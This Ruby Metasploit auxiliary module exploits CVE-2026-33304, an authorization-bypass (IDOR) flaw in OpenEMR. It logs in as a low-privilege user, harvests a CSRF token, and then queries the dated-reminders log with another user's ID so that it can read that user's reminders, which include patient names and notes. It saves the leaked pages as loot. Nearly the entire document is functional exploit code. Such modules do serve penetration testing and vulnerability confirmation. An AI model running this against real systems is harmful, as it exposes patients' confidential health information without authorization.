##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name'           => 'OpenEMR prior to 8.0.0.2 Dated Reminders Log IDOR',
        'Description'    => %q{
          IDOR / authorization bypass (CWE-639) in OpenEMR prior to 8.0.0.2.
          interface/main/dated_reminders/dated_reminders_log.php passes the GET
          arrays sentBy[] and sentTo[] directly into logRemindersArray()
          (dr.dr_from_ID / dated_reminders_link.to_id) with no check that the
          requester owns those IDs. Any authenticated user can read other users'
          dated reminders, including patient names and free-text content.
        },
        'Author'         => [
          'AMENDER',
          'Rezwanul Haque'
        ],
        'License'        => MSF_LICENSE,
        'References'     => [
          ['CVE', '2026-33304']
        ],
        'DisclosureDate' => 'Mar 25, 2026',
        'Notes'          => {
          'Stability'   => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'Username for authentication', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'Password for authentication', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default']),
        OptString.new('TARGETUSERID', [true, 'User ID to read reminders from (1 = admin)', '1']),
        OptString.new('CONFIRM_MARKER', [false, 'String to confirm vulnerability', 'AMNDRREMx7'])
      ]
    )
  end

  def target_uri
    normalize_uri(datastore['TARGETURI'])
  end

  def site
    datastore['SITE']
  end

  def login_screen_path
    normalize_uri(target_uri, 'interface', 'login_screen.php')
  end

  def login_path
    normalize_uri(target_uri, 'interface', 'main', 'main_screen.php')
  end

  def csrf_source_path
    normalize_uri(target_uri, 'interface', 'main', 'finder', 'dynamic_finder.php')
  end

  def vuln_path
    normalize_uri(target_uri, 'interface', 'main', 'dated_reminders', 'dated_reminders_log.php')
  end

  def do_login
    print_status('Seeding PHP session via login_screen.php...')
    res = send_request_cgi(
      'method' => 'GET',
      'uri'    => login_screen_path,
      'vars_get' => {
        'site' => site
      }
    )

    unless res
      print_error('No response from login screen')
      return nil
    end

    cookies = res.get_cookies
    if cookies.to_s.empty?
      print_error('No session cookie received from login screen')
      return nil
    end

    print_status("Session cookie obtained: #{cookies[0..60]}...")

    print_status("Authenticating as '#{datastore['USERNAME']}'...")
    res = send_request_cgi(
      'method'   => 'POST',
      'uri'      => login_path,
      'cookie'   => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => site
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider'                 => 'Default',
        'authUser'                     => datastore['USERNAME'],
        'clearPass'                    => datastore['PASSWORD']
      }
    )

    unless res
      print_error('No response from login request')
      return nil
    end

    # Update cookies if new ones provided
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?

    # Check for login failure indicators
    location = res.headers['Location'].to_s
    body = res.body.to_s

    if location.include?('login_screen.php') || location.include?('error=1') ||
       body.include?('login_screen.php') || body.include?('error=1')
      print_error('Login failed - invalid credentials or site')
      return nil
    end

    # Two-phase login: must follow redirect to token_main URL
    unless location.include?('token_main')
      print_error('Login response does not contain token_main redirect - login may have failed')
      return nil
    end

    print_status('Following token_main redirect to finalize session...')
    res = send_request_cgi(
      'method' => 'GET',
      'uri'    => location,
      'cookie' => cookies
    )

    unless res
      print_error('No response from token_main redirect')
      return nil
    end

    # Update cookies again after redirect
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?

    print_good('Authentication successful')
    cookies
  end

  def get_csrf_token(cookies)
    print_status('Fetching CSRF token from dynamic_finder.php...')
    res = send_request_cgi(
      'method'   => 'GET',
      'uri'      => csrf_source_path,
      'cookie'   => cookies,
      'vars_get' => {
        'site' => site
      }
    )

    unless res && res.body
      print_error('No response when fetching CSRF token')
      return nil
    end

    body = res.body.to_s

    # Check for session issues
    if body.include?('Site ID is missing') || body.include?('login_screen.php') ||
       body.include?('session timeout')
      print_error('Session invalid when fetching CSRF token')
      return nil
    end

    # Extract CSRF token - handle both attribute orders
    token = nil
    # name before value
    if body =~ /name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/
      token = ::Regexp.last_match(1)
    # value before name
    elsif body =~ /value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/
      token = ::Regexp.last_match(1)
    end

    if token.nil? || token.empty?
      print_error('Could not extract CSRF token')
      return nil
    end

    print_status("CSRF token obtained: #{token[0..20]}...")
    token
  end

  def exploit_idor(cookies, csrf_token)
    target_user_id = datastore['TARGETUSERID']
    print_status("Exploiting IDOR - reading reminders for user ID #{target_user_id}...")

    res = send_request_cgi(
      'method'   => 'GET',
      'uri'      => vuln_path,
      'cookie'   => cookies,
      'vars_get' => {
        'site'            => site,
        'csrf_token_form' => csrf_token,
        'sentBy[]'        => target_user_id
      }
    )

    unless res
      print_error('No response from vulnerable endpoint')
      return nil
    end

    res
  end

  def run
    cookies = do_login
    return if cookies.nil?

    csrf_token = get_csrf_token(cookies)
    return if csrf_token.nil?

    res = exploit_idor(cookies, csrf_token)
    return if res.nil?

    body = res.body.to_s

    # Check for failure markers
    if body.include?('csrfNotVerified')
      print_error('CSRF verification failed')
      return
    end

    if body.include?('login_screen.php')
      print_error('Session expired or invalid - redirected to login')
      return
    end

    if body.include?('Site ID is missing')
      print_error('Site ID missing from session data')
      return
    end

    if body.include?('session timeout')
      print_error('Session timeout detected')
      return
    end

    # Check for confirmation marker
    confirm_marker = datastore['CONFIRM_MARKER']
    if confirm_marker && !confirm_marker.empty? && body.include?(confirm_marker)
      print_good("CVE-2026-33304 CONFIRMED - cross-user dated-reminder disclosure via sentBy[]")
      print_good("Low-priv user '#{datastore['USERNAME']}' read user ID #{datastore['TARGETUSERID']}'s reminders")

      # Extract context around the marker
      idx = body.index(confirm_marker)
      if idx
        start_idx = [0, idx - 100].max
        end_idx = [body.length, idx + confirm_marker.length + 100].min
        snippet = body[start_idx..end_idx].gsub(/\s+/, ' ').strip
        print_good("Evidence: ...#{snippet}...")
      end

      # Store the leaked data
      loot_path = store_loot(
        'openemr.dated_reminders',
        'text/html',
        rhost,
        body,
        'dated_reminders_log.html',
        'OpenEMR Dated Reminders IDOR Disclosure'
      )
      print_good("Leaked data saved to: #{loot_path}")

      report_vuln(
        host: rhost,
        port: rport,
        name: name,
        refs: references,
        info: "IDOR vulnerability confirmed - user #{datastore['USERNAME']} accessed user ID #{datastore['TARGETUSERID']}'s dated reminders"
      )
    elsif body.length > 500 && !body.include?('No reminders found')
      # Partial confirmation - got substantial response without explicit marker
      print_warning('Received response data but confirmation marker not found')
      print_warning('The vulnerability may still be present - check response manually')

      loot_path = store_loot(
        'openemr.dated_reminders',
        'text/html',
        rhost,
        body,
        'dated_reminders_log.html',
        'OpenEMR Dated Reminders Response'
      )
      print_status("Response saved to: #{loot_path}")
    else
      print_error("Vulnerability not confirmed - marker '#{confirm_marker}' not found in response")
      print_error('The seeded test data may be missing or the vulnerability is patched')
    end
  end
end
